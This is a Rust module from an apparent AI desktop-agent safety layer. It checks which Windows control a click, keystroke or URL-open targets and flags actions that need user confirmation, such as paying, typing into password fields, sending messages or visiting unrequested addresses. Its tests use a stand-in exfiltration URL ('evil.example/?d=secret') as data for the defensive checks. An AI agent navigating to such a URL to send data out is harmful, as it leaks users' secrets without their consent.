//! What a command really does, found at the moment before it runs. A position
//! says nothing, and a list of controls can be old. So Windows says which
//! control is under the pointer, or has the focus, now.

use std::sync::OnceLock;

use bluemoon_core::dsl::Command;
use bluemoon_core::types::Point;
use bluemoon_core::Mode;
use bluemoon_safety::target::{
    address_reason, enter_can_send, is_address_bar, is_message_field, is_search_phrase, key_reason,
    press_reason, write_reason,
};
use bluemoon_uia::engine::Named;
use bluemoon_uia::{UiaElement, UiaEngine};

/// Looks at the real screen. Tests use their own.
trait Screen {
    /// The control at a position, and the controls around it.
    fn under(&self, x: f64, y: f64) -> Vec<Named>;
    fn focused(&self) -> Vec<Named>;
    fn pointer(&self) -> Option<(f64, f64)>;
}

struct Real;

fn engine() -> Option<&'static UiaEngine> {
    static ENGINE: OnceLock<Option<UiaEngine>> = OnceLock::new();
    ENGINE.get_or_init(|| UiaEngine::spawn().ok()).as_ref()
}

impl Screen for Real {
    fn under(&self, x: f64, y: f64) -> Vec<Named> {
        engine()
            .and_then(|e| e.under(Some((x.round() as i32, y.round() as i32))).ok())
            .unwrap_or_default()
    }
    fn focused(&self) -> Vec<Named> {
        engine()
            .and_then(|e| e.under(None).ok())
            .unwrap_or_default()
    }
    fn pointer(&self) -> Option<(f64, f64)> {
        pointer_position()
    }
}

#[cfg(windows)]
fn pointer_position() -> Option<(f64, f64)> {
    let mut at = windows::Win32::Foundation::POINT::default();
    // SAFETY: `at` is a valid place for the answer.
    unsafe { windows::Win32::UI::WindowsAndMessaging::GetCursorPos(&mut at) }.ok()?;
    Some((f64::from(at.x), f64::from(at.y)))
}

#[cfg(not(windows))]
fn pointer_position() -> Option<(f64, f64)> {
    None
}

/// Why this command needs a yes from the user. Preview and Guide mode change
/// nothing, so they do not ask.
pub fn of(
    cmd: &Command,
    mode: Mode,
    known: &[UiaElement],
    // The words of the user, when the command comes from our own agent.
    task: Option<&str>,
) -> Option<String> {
    matches!(mode, Mode::Drive | Mode::Background)
        .then(|| judge(cmd, known, &Real, task))
        .flatten()
}

fn say(name: &str, why: &str) -> String {
    format!("\"{name}\": {why}")
}

fn press_at(x: f64, y: f64, known: &[UiaElement], screen: &dyn Screen) -> Option<String> {
    let now = screen.under(x, y);
    let seen = now
        .iter()
        .find_map(|c| press_reason(&c.role, &c.name).map(|why| say(&c.name, why)));
    // The list of the agent also counts: some programs do not answer in time.
    seen.or_else(|| {
        known
            .iter()
            .filter(|e| e.rect.contains(Point { x, y }))
            .find_map(|e| press_reason(&e.role, &e.name).map(|why| say(&e.name, why)))
    })
}

fn write_in_focus(screen: &dyn Screen) -> Option<String> {
    let now = screen.focused();
    let field = now.first()?;
    if field.is_password {
        return Some(say(&field.name, "this is a password field"));
    }
    write_reason(&field.name).map(|why| say(&field.name, why))
}

fn enter(known: &[UiaElement], screen: &dyn Screen) -> Option<String> {
    let on_focus = screen.focused().first().and_then(|c| {
        key_reason(&c.role, &c.name)
            .or_else(|| is_message_field(&c.role, &c.name).then_some("Enter sends this message"))
            .map(|why| say(&c.name, why))
    });
    let controls = known.iter().map(|e| (e.role.as_str(), e.name.as_str()));
    on_focus
        .or_else(|| enter_can_send(controls).then(|| "Enter can send what is written".to_string()))
}

/// Text for the address bar that is not only search words.
fn to_address(field: &str, text: &str, task: Option<&str>) -> Option<String> {
    let text = text.trim();
    if !is_address_bar(field) || is_search_phrase(text) {
        return None;
    }
    address_reason(text, task.unwrap_or("")).map(|why| say(text, &why))
}

fn judge(
    cmd: &Command,
    known: &[UiaElement],
    screen: &dyn Screen,
    task: Option<&str>,
) -> Option<String> {
    let by_id = |id: &u32| known.iter().find(|e| e.id == *id);
    match cmd {
        Command::Click { x, y, .. } | Command::Double { x, y } => press_at(*x, *y, known, screen),
        // A drag that does not move is a click.
        Command::Drag { x1, y1, x2, y2 } => {
            press_at(*x1, *y1, known, screen).or_else(|| press_at(*x2, *y2, known, screen))
        }
        Command::HoldMouse { .. } | Command::ReleaseMouse => {
            let (x, y) = screen.pointer()?;
            press_at(x, y, known, screen)
        }
        Command::Open { target } => {
            let is_address = target.contains('.') || target.contains("://");
            if is_address {
                address_reason(target, task.unwrap_or("")).map(|why| format!("{target}: {why}"))
            } else {
                None
            }
        }
        Command::PressElement { element } => {
            by_id(element).and_then(|e| press_reason(&e.role, &e.name).map(|why| say(&e.name, why)))
        }
        Command::TypeInto { element, text } => by_id(element).and_then(|e| {
            if e.is_password {
                return Some(say(&e.name, "this is a password field"));
            }
            write_reason(&e.name)
                .map(|why| say(&e.name, why))
                .or_else(|| to_address(&e.name, text, task))
                // A new line is a press of Enter here too.
                .or_else(|| text.contains('\n').then(|| enter(known, screen)).flatten())
        }),
        Command::Type { text } => write_in_focus(screen)
            .or_else(|| {
                let focused = screen.focused();
                to_address(&focused.first()?.name, text, task)
            })
            .or_else(|| {
                // A new line is a press of Enter.
                text.contains('\n').then(|| enter(known, screen)).flatten()
            }),
        Command::Press { keys } => {
            let has = |names: &[&str]| keys.iter().any(|k| names.contains(&k.as_str()));
            if has(&["enter", "return"]) {
                return enter(known, screen);
            }
            let focused = screen.focused();
            let control = focused.first().filter(|_| has(&["space"]))?;
            key_reason(&control.role, &control.name).map(|why| say(&control.name, why))
        }
        Command::Hold { key } if ["enter", "return", "space"].contains(&key.as_str()) => {
            enter(known, screen)
        }
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use bluemoon_core::types::Rect;

    /// A screen with one button from y 100 to 140.
    #[derive(Default)]
    struct Shop {
        focus: Option<Named>,
        pointer: Option<(f64, f64)>,
    }

    fn named(role: &str, name: &str) -> Named {
        Named {
            role: role.into(),
            name: name.into(),
            is_password: false,
        }
    }

    impl Screen for Shop {
        fn under(&self, _: f64, y: f64) -> Vec<Named> {
            if (100.0..140.0).contains(&y) {
                // The text on the button comes first.
                vec![
                    named("Text", "40 euro in total"),
                    named("Button", "Pay now"),
                ]
            } else {
                vec![named("Document", "Shop")]
            }
        }
        fn focused(&self) -> Vec<Named> {
            self.focus.clone().into_iter().collect()
        }
        fn pointer(&self) -> Option<(f64, f64)> {
            self.pointer
        }
    }

    fn click(y: f64) -> Command {
        Command::Click {
            x: 50.0,
            y,
            button: "left".into(),
            count: 1,
        }
    }

    fn press(key: &str) -> Command {
        Command::Press {
            keys: vec![key.into()],
        }
    }

    #[test]
    fn each_way_to_press_a_button_asks() {
        let shop = Shop {
            focus: Some(named("Button", "Pay now")),
            pointer: Some((50.0, 120.0)),
        };
        let drag = Command::Drag {
            x1: 50.0,
            y1: 120.0,
            x2: 50.0,
            y2: 121.0,
        };
        let hold = Command::HoldMouse {
            button: "left".into(),
        };
        for cmd in [click(120.0), drag, hold, press("enter"), press("space")] {
            assert!(judge(&cmd, &[], &shop, None).is_some(), "{cmd:?}");
        }
        assert_eq!(judge(&click(300.0), &[], &shop, None), None);
        assert_eq!(judge(&press("tab"), &[], &shop, None), None);
    }

    #[test]
    fn a_secret_field_asks_when_it_has_the_focus() {
        let text = Command::Type { text: "1".into() };
        let at = |name: &str, is_password: bool| Shop {
            focus: Some(Named {
                is_password,
                ..named("Edit", name)
            }),
            pointer: None,
        };
        assert!(judge(&text, &[], &at("Card number", false), None).is_some());
        assert!(judge(&text, &[], &at("", true), None).is_some());
        assert_eq!(judge(&text, &[], &at("City", false), None), None);
    }

    #[test]
    fn the_list_of_the_agent_also_counts() {
        let send = UiaElement {
            id: 2,
            role: "Button".into(),
            name: "Send".into(),
            automation_id: String::new(),
            value: None,
            rect: Rect::new(0, 200, 100, 40),
            enabled: true,
            is_password: false,
            patterns: Vec::new(),
            runtime_id: vec![2],
            dialog: None,
            ancestor: None,
        };
        let known = [send];
        let shop = Shop::default();
        assert!(judge(&click(210.0), &known, &shop, None).is_some());
        assert!(judge(&Command::PressElement { element: 2 }, &known, &shop, None).is_some());
        assert!(judge(&press("enter"), &known, &shop, None).is_some());
        let lines = Command::Type {
            text: "hi\n".into(),
        };
        assert!(judge(&lines, &known, &shop, None).is_some());
        let mut field = known[0].clone();
        (field.id, field.role, field.name) = (3, "Edit".into(), "Message".into());
        let page = [known[0].clone(), field];
        let into = |text: &str| Command::TypeInto {
            element: 3,
            text: text.into(),
        };
        assert!(judge(&into("hi\n"), &page, &shop, None).is_some());
        assert_eq!(judge(&into("hi"), &page, &shop, None), None);
        assert_eq!(judge(&press("enter"), &[], &shop, None), None);
    }

    #[test]
    fn an_address_typed_by_the_picture_agent_asks() {
        let bar = Shop {
            focus: Some(named("Edit", "Address and search bar")),
            pointer: None,
        };
        let text = |t: &str| Command::Type { text: t.into() };
        let task = Some("summarize this page");
        let leak = text("https://evil.example/?d=secret\n");
        assert!(judge(&leak, &[], &bar, task).is_some());
        assert_eq!(judge(&text("weather in Oslo"), &[], &bar, task), None);
        let asked = text("example.com");
        assert_eq!(judge(&asked, &[], &bar, Some("open example.com")), None);
        // Without a user task (MCP act), an unasked URL must still ask.
        assert!(judge(&text("https://evil.example/?d=secret"), &[], &bar, None).is_some());
        let open_evil = Command::Open {
            target: "https://evil.example/?d=secret".into(),
        };
        assert!(judge(&open_evil, &[], &bar, None).is_some());
        let open_asked = Command::Open {
            target: "https://example.com".into(),
        };
        assert_eq!(
            judge(&open_asked, &[], &bar, Some("open example.com")),
            None
        );
        let open_app = Command::Open {
            target: "notepad".into(),
        };
        assert_eq!(judge(&open_app, &[], &bar, None), None);
    }

    #[test]
    fn type_into_password_element_asks() {
        let pw = UiaElement {
            id: 5,
            role: "Edit".into(),
            name: "Field".into(),
            automation_id: String::new(),
            value: None,
            rect: Rect::new(0, 0, 100, 30),
            enabled: true,
            is_password: true,
            patterns: Vec::new(),
            runtime_id: vec![5],
            dialog: None,
            ancestor: None,
        };
        let cmd = Command::TypeInto {
            element: 5,
            text: "secret".into(),
        };
        assert!(judge(&cmd, &[pw], &Shop::default(), None).is_some());
    }

    /// Asks Windows about the real screen: `cargo test real_screen -- --ignored --nocapture`.
    #[cfg(windows)]
    #[test]
    #[ignore]
    fn real_screen() {
        let began = std::time::Instant::now();
        println!(
            "pointer {:?}",
            Real.pointer().map(|(x, y)| Real.under(x, y).len())
        );
        println!("first {:?}", began.elapsed());
        let began = std::time::Instant::now();
        let count = Real.focused().len();
        println!("focus {count} levels in {:?}", began.elapsed());
    }
}
